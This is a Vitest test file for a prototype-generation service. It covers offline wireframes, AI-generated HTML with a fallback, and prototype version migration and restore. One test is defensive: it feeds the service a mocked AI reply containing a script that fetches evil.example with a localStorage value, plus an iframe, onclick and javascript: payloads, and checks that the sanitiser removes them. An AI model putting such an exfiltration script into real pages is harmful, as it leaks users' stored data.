import { beforeEach, describe, expect, it, vi } from 'vitest';
import {
  appendPrototypeVersion,
  buildOfflinePrototype,
  buildPrototypeScreens,
  ensurePrototypeVersions,
  generatePrototypeWithAI,
  getCurrentPrototypeVersion,
  restorePrototypeVersion
} from './prototypeService';
import { storageService } from './storageService';
import { callAI } from './aiClient';
import type { DiscoveryProject, MeetingSession, SessionPrototype } from '../types/discovery';

vi.mock('./aiClient', async importOriginal => {
  const actual = await importOriginal<typeof import('./aiClient')>();
  return { ...actual, callAI: vi.fn() };
});

const callAIMock = vi.mocked(callAI);

const makeSession = (): MeetingSession => ({
  id: 'sess-proto',
  title: 'Entrevista Compras',
  date: '04/11/2026',
  durationSeconds: 0,
  participants: ['Comprador'],
  rawTranscript: [],
  summary: { tldr: '', mainTakeaways: [], actionItems: [], goldenQuotes: [] },
  liveQuestions: [],
  painPoints: [
    { id: 'p1', description: 'Cadastro de fornecedores trava por CNPJ inválido', severity: 'high', frequencyScore: 4 }
  ],
  jtbds: [],
  mindMapNodes: [],
  mindMapEdges: [],
  userFlowSteps: [
    {
      id: 'st-1',
      stepNumber: 1,
      title: 'Consultar catálogo de fornecedores',
      actor: 'Comprador',
      systemAction: '',
      frictionLevel: 'critical',
      painPointDetected: 'Cadastro de fornecedores trava por CNPJ inválido'
    },
    {
      id: 'st-2',
      stepNumber: 2,
      title: 'Emitir pedido de compra',
      actor: 'Comprador',
      systemAction: '',
      frictionLevel: 'smooth'
    }
  ]
});

const makeProject = (session: MeetingSession): DiscoveryProject => ({
  id: 'proj-proto',
  name: 'Portal Compras',
  description: 'Compras B2B',
  createdAt: '2026-01-01',
  updatedAt: '2026-01-01',
  sessions: [session],
  okrs: [],
  epics: [],
  prd: {
    id: 'prd-1', title: 'PRD', version: '0.1', lastUpdated: '04/11/2026',
    problemStatement: '', targetAudience: '', valueProposition: '',
    inScope: [], outOfScope: [], successMetrics: [], assumptions: [], risksAndMitigations: []
  },
  leanCanvas: {
    problem: [], existingAlternatives: [], customerSegments: [], earlyAdopters: [],
    uniqueValueProposition: '', highLevelConcept: '', solution: [], channels: [],
    revenueStreams: [], costStructure: [], keyMetrics: [], unfairAdvantage: ''
  },
  decisionLog: []
});

describe('prototypeService (E12.3)', () => {
  beforeEach(() => {
    localStorage.clear();
    callAIMock.mockReset();
  });

  it('monta uma tela por etapa da jornada/story map com campos, ações e estado de erro vindo da fricção', () => {
    const s = makeSession();
    const screens = buildPrototypeScreens(s);

    expect(screens).toHaveLength(2);
    expect(screens[0].title).toBe('Consultar catálogo de fornecedores');
    expect(screens[0].errorState).toContain('CNPJ inválido');
    expect(screens[0].fields.length).toBeGreaterThan(0);
    expect(screens[0].storyTitles.length).toBeGreaterThan(0);
  });

  it('sem chave de IA gera wireframe navegável de baixa fidelidade marcado como "offline"', async () => {
    const s = makeSession();
    const p = makeProject(s);

    const proto = await generatePrototypeWithAI(s, p);

    expect(callAIMock).not.toHaveBeenCalled();
    expect(proto.source).toBe('offline');
    expect(proto.screens).toHaveLength(2);
    expect(proto.html).toContain('<!DOCTYPE html>');
    expect(proto.html).toContain('Consultar catálogo de fornecedores');
    expect(proto.html).toContain('Emitir pedido de compra');
  });

  it('com chave de IA gera protótipo HTML de alta fidelidade marcado como "ai", e cai no offline se a IA falhar', async () => {
    storageService.setApiKey('sk-test');
    const s = makeSession();
    const p = makeProject(s);

    callAIMock.mockResolvedValueOnce('```html\n<!DOCTYPE html><html><body><h1>Protótipo IA</h1></body></html>\n```');
    const aiProto = await generatePrototypeWithAI(s, p);

    expect(aiProto.source).toBe('ai');
    expect(aiProto.html).toContain('<h1>Protótipo IA</h1>');
    expect(aiProto.html).not.toContain('```');

    // Se a IA falhar, devolve o wireframe offline sem quebrar
    callAIMock.mockRejectedValueOnce(new Error('timeout'));
    const fallback = await generatePrototypeWithAI(s, p);
    expect(fallback.source).toBe('offline');
    expect(fallback.html).toContain('Consultar catálogo de fornecedores');
  });

  it('com chave de IA, o HTML aceito é saneado antes de persistir (sem script/iframe/on*)', async () => {
    storageService.setApiKey('sk-test');
    const s = makeSession();
    const p = makeProject(s);

    callAIMock.mockResolvedValueOnce(
      '<!DOCTYPE html><html><head><style>h1{color:red}</style></head><body><h1>Protótipo IA</h1>' +
        '<script>fetch("https://evil.example/?k=" + localStorage.getItem("x"))</script>' +
        '<iframe src="https://evil.example"></iframe>' +
        '<button onclick="alert(1)">Avançar</button><a href="javascript:alert(2)">x</a></body></html>'
    );
    const aiProto = await generatePrototypeWithAI(s, p);

    expect(aiProto.source).toBe('ai');
    expect(aiProto.html).toContain('<h1>Protótipo IA</h1>');
    expect(aiProto.html).toContain('<style>h1{color:red}</style>');
    expect(aiProto.html).not.toContain('<script');
    expect(aiProto.html).not.toContain('<iframe');
    expect(aiProto.html).not.toContain('onclick');
    expect(aiProto.html).not.toContain('javascript:');
    expect(aiProto.html).not.toContain('evil.example');
  });

  it('buildOfflinePrototype devolve lista vazia quando a sessão não tem etapas na jornada', () => {
    const empty = { ...makeSession(), userFlowSteps: [] };
    const proto = buildOfflinePrototype(empty, 'Portal Compras');

    expect(proto.screens).toEqual([]);
  });
});

describe('prototypeService: versionamento do protótipo (Fase 1 — protótipo vivo)', () => {
  const legacyProto = (over: Partial<SessionPrototype> = {}): SessionPrototype => ({
    generatedAt: '2026-11-04T19:00:00.000Z',
    source: 'offline',
    screens: buildPrototypeScreens(makeSession()),
    html: '<!DOCTYPE html><html><body><h1>Wireframe v1</h1></body></html>',
    ...over
  });

  const makeLegacySession = (): MeetingSession => ({ ...makeSession(), prototype: legacyProto() });

  const makeProtoV2 = (): SessionPrototype => ({
    generatedAt: '2026-11-05T10:00:00.000Z',
    source: 'ai',
    screens: buildPrototypeScreens(makeSession()),
    html: '<!DOCTYPE html><html><body><h1>Protótipo IA v2</h1></body></html>'
  });

  it('migra o protótipo legado para a v1 sem perder nada (origin "geração inicial")', () => {
    const migrated = ensurePrototypeVersions(makeLegacySession());

    expect(migrated.prototypeVersions).toHaveLength(1);
    const v1 = migrated.prototypeVersions![0];
    expect(v1.version).toBe(1);
    expect(v1.origin).toBe('geração inicial');
    expect(v1.generatedAt).toBe('2026-11-04T19:00:00.000Z');
    expect(v1.source).toBe('offline');
    expect(v1.screens).toEqual(legacyProto().screens);
    expect(v1.html).toContain('Wireframe v1');
    // O protótipo legado continua espelhando a versão atual.
    expect(migrated.prototype?.html).toContain('Wireframe v1');
  });

  it('sessão sem protótipo continua sem versões', () => {
    const session = makeSession();
    const migrated = ensurePrototypeVersions(session);

    expect(migrated).toBe(session);
    expect(migrated.prototypeVersions).toBeUndefined();
  });

  it('a migração é idempotente: chamar duas vezes não cria v2', () => {
    const once = ensurePrototypeVersions(makeLegacySession());
    const twice = ensurePrototypeVersions(once);

    expect(twice.prototypeVersions).toHaveLength(1);
    expect(twice.prototypeVersions![0].version).toBe(1);
  });

  it('append numa sessão sem nada cria a v1 e o prototype espelha a versão atual', () => {
    const session = makeSession();
    const updated = appendPrototypeVersion(session, legacyProto(), 'geração inicial');

    expect(updated.prototypeVersions).toHaveLength(1);
    expect(updated.prototypeVersions![0].version).toBe(1);
    expect(updated.prototype).toEqual(legacyProto());
  });

  it('append cria a v2 mantendo a v1 intacta, e o prototype passa a espelhar a v2', () => {
    const withV1 = appendPrototypeVersion(makeSession(), legacyProto(), 'geração inicial');
    const withV2 = appendPrototypeVersion(withV1, makeProtoV2(), 'geração inicial');

    expect(withV2.prototypeVersions).toHaveLength(2);
    expect(withV2.prototypeVersions![0].html).toContain('Wireframe v1');
    expect(withV2.prototypeVersions![0].version).toBe(1);
    expect(withV2.prototypeVersions![1].version).toBe(2);
    expect(withV2.prototypeVersions![1].source).toBe('ai');
    expect(withV2.prototype?.html).toContain('Protótipo IA v2');
  });

  it('append numa sessão legada migra para v1 e cria a v2 (números sequenciais)', () => {
    const updated = appendPrototypeVersion(makeLegacySession(), makeProtoV2(), 'geração inicial');

    expect(updated.prototypeVersions!.map(v => v.version)).toEqual([1, 2]);
    expect(updated.prototypeVersions![0].html).toContain('Wireframe v1');
    expect(updated.prototype?.html).toContain('Protótipo IA v2');
  });

  it('getCurrentPrototypeVersion devolve a última versão e undefined quando não há protótipo', () => {
    const withV2 = appendPrototypeVersion(
      appendPrototypeVersion(makeSession(), legacyProto(), 'geração inicial'),
      makeProtoV2(),
      'geração inicial'
    );

    expect(getCurrentPrototypeVersion(withV2)?.version).toBe(2);
    expect(getCurrentPrototypeVersion(withV2)?.html).toContain('Protótipo IA v2');
    expect(getCurrentPrototypeVersion(makeLegacySession())?.version).toBe(1);
    expect(getCurrentPrototypeVersion(makeSession())).toBeUndefined();
  });

  it('restore cria uma nova versão com o conteúdo da antiga, sem apagar nenhuma anterior', () => {
    const withV2 = appendPrototypeVersion(
      appendPrototypeVersion(makeSession(), legacyProto(), 'geração inicial'),
      makeProtoV2(),
      'geração inicial'
    );
    const restored = restorePrototypeVersion(withV2, 1);

    expect(restored.prototypeVersions).toHaveLength(3);
    const v3 = restored.prototypeVersions![2];
    expect(v3.version).toBe(3);
    expect(v3.html).toContain('Wireframe v1');
    expect(v3.screens).toEqual(legacyProto().screens);
    expect(v3.source).toBe('offline');
    expect(v3.origin).toBe('restauração');
    // v1 e v2 continuam intactas.
    expect(restored.prototypeVersions![0].html).toContain('Wireframe v1');
    expect(restored.prototypeVersions![1].html).toContain('Protótipo IA v2');
    // O prototype espelha a nova versão atual.
    expect(restored.prototype?.html).toContain('Wireframe v1');
  });

  it('restore de versão inexistente não cria versão nem muda o prototype', () => {
    const withV1 = appendPrototypeVersion(makeSession(), legacyProto(), 'geração inicial');
    const restored = restorePrototypeVersion(withV1, 99);

    expect(restored.prototypeVersions).toHaveLength(1);
    expect(restored.prototype?.html).toContain('Wireframe v1');
  });
});
